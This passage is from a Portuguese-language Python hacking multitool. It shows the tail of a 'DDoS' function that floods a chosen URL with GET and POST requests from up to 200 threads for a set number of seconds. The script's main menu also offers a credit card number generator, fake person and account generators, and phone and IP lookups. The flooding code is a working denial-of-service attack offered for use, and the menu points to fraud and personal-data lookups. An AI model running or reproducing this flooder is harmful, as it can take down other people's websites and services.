        duracao = int(input(f"{cor['roxo']}Duração em segundos (padrão 30): {cor['verde']}") or 30)
    except:
        threads = 200
        duracao = 30

    print(f"{cor['roxo']}\n[*] ALVO: {url}")
    print(f"[*] THREADS: {threads}")
    print(f"[*] DURAÇÃO: {duracao} segundos{cor['fecha']}")
    print(f"{cor['verde']}[!] Pressione Ctrl+C para interromper.{cor['fecha']}")

    stop_flag = False

    def ataque():
        while not stop_flag:
            try:
                requests.get(url, timeout=2, headers={"User-Agent": "Mozilla/5.0"})
                requests.post(url, data={"a": "b"}, timeout=2)
            except:
                pass

    threads_list = []
    for _ in range(threads):
        t = threading.Thread(target=ataque)
        t.start()
        threads_list.append(t)

    time.sleep(duracao)
    stop_flag = True

    for t in threads_list:
        t.join()

    print(f"{cor['roxo']}\n[+] Ataque DDoS finalizado após {duracao} segundos.{cor['fecha']}")
    input(f"{cor['verde']}Pressione ENTER para continuar...{cor['fecha']}")

# ========== MENU PRINCIPAL ==========
def menu():
    limpar(0.100)
    print(f"""{cor["verde"]}
 ╔╦╗╦ ╦╔╦╗ 
 ║ ╠═╣║║║ 
 ╩ ╩ ╩╩ ╩ 
 ╔═╗╦ ╦╔═╗╔═╗
 ║╣ ╚╦╝║╣ ╚═╗
 ╚═╝ ╩ ╚═╝╚═╝
 {cor["fecha"]}""")
    print(f"{cor['verde']}━━━━━━━━━━━‹{cor['fecha']}{cor['roxo']}◆{cor['fecha']}{cor['verde']}›━━━━━━━━━━━{cor['fecha']}")
    print(f"{cor['verde']}[{cor['fecha']}{cor['roxo']}1{cor['fecha']}{cor['verde']}]{cor['roxo']}-->{cor['fecha']} {cor['verde']}Basico{cor['fecha']}")
    print(f"{cor['verde']}[{cor['fecha']}{cor['roxo']}2{cor['fecha']}{cor['verde']}]{cor['roxo']}-->{cor['fecha']} {cor['verde']}Redes{cor['fecha']}")
    print(f"{cor['verde']}[{cor['fecha']}{cor['roxo']}3{cor['fecha']}{cor['verde']}]{cor['roxo']}-->{cor['fecha']} {cor['verde']}Gerador CC{cor['fecha']}")
    print(f"{cor['verde']}[{cor['fecha']}{cor['roxo']}4{cor['fecha']}{cor['verde']}]{cor['roxo']}-->{cor['fecha']} {cor['verde']}Gerador de Pessoas{cor['fecha']}")
    print(f"{cor['verde']}[{cor['fecha']}{cor['roxo']}5{cor['fecha']}{cor['verde']}]{cor['roxo']}-->{cor['fecha']} {cor['verde']}Gerador de Contas{cor['fecha']}")
    print(f"{cor['verde']}[{cor['fecha']}{cor['roxo']}6{cor['fecha']}{cor['verde']}]{cor['roxo']}-->{cor['fecha']} {cor['verde']}Consultar Ip{cor['fecha']}")
    print(f"{cor['verde']}[{cor['fecha']}{cor['roxo']}7{cor['fecha']}{cor['verde']}]{cor['roxo']}-->{cor['fecha']} {cor['verde']}Consultar Tel{cor['fecha']}")
    print(f"{cor['verde']}[{cor['fecha']}{cor['roxo']}8{cor['fecha']}{cor['verde']}]{cor['roxo']}-->{cor['fecha']} {cor['verde']}Consultar Cep{cor['fecha']}")
    print(f"{cor['verde']}[{cor['fecha']}{cor['roxo']}9{cor['fecha']}{cor['verde']}]{cor['roxo']}-->{cor['fecha']} {cor['verde']}Consultar CNPJ{cor['fecha']}")
    print(f"{cor['verde']}[{cor['fecha']}{cor['roxo']}10{cor['fecha']}{cor['verde']}]{cor['roxo']}-->{cor['fecha']} {cor['verde']}Info{cor['fecha']}")
    print(f"{cor['verde']}[{cor['fecha']}{cor['roxo']}11{cor['fecha']}{cor['verde']}]{cor['roxo']}-->{cor['fecha']} {cor['verde']}DDoS{cor['fecha']}")
    print(f"{cor['verde']}[{cor['fecha']}{cor['roxo']}99{cor['fecha']}{cor['verde']}]{cor['roxo']}-->{cor['fecha']} {cor['verde']}Exit{cor['fecha']}")
    print(f"{cor['verde']}━━━━━━━━━━━‹{cor['fecha']}{cor['roxo']}◆{cor['fecha']}{cor['verde']}›━━━━━━━━━━━{cor['fecha']}")
    return input(f'{cor["verde"]}--> {cor["fecha"]}{cor["roxo"]}')

# ========== LOOP PRINCIPAL ==========
while True:
    cmd = menu()
    if cmd == "1":
        outros()
    elif cmd == "2":
        redes()
    elif cmd == "3":
        gerar_cc()
    elif cmd == "4":
        gerar_pessoa()
    elif cmd == "5":
        menu_senhasEemail()
    elif cmd == "6":
        consultar_ip()
    elif cmd == "7":
        puxar_tel()
    elif cmd == "8":
        consultar_cep()
    elif cmd == "9":
        consultar_cnpj()
    elif cmd == "10":
        menu_info()
    elif cmd == "11":
        ddos()
    elif cmd == "99":
        print(f"{cor['verde']}Programa finalizado!{cor['fecha']}")
        break
    else:
        print("\033[1;31mNúmero não existente!!!\033[m")
        time.sleep(0.800)
        continue
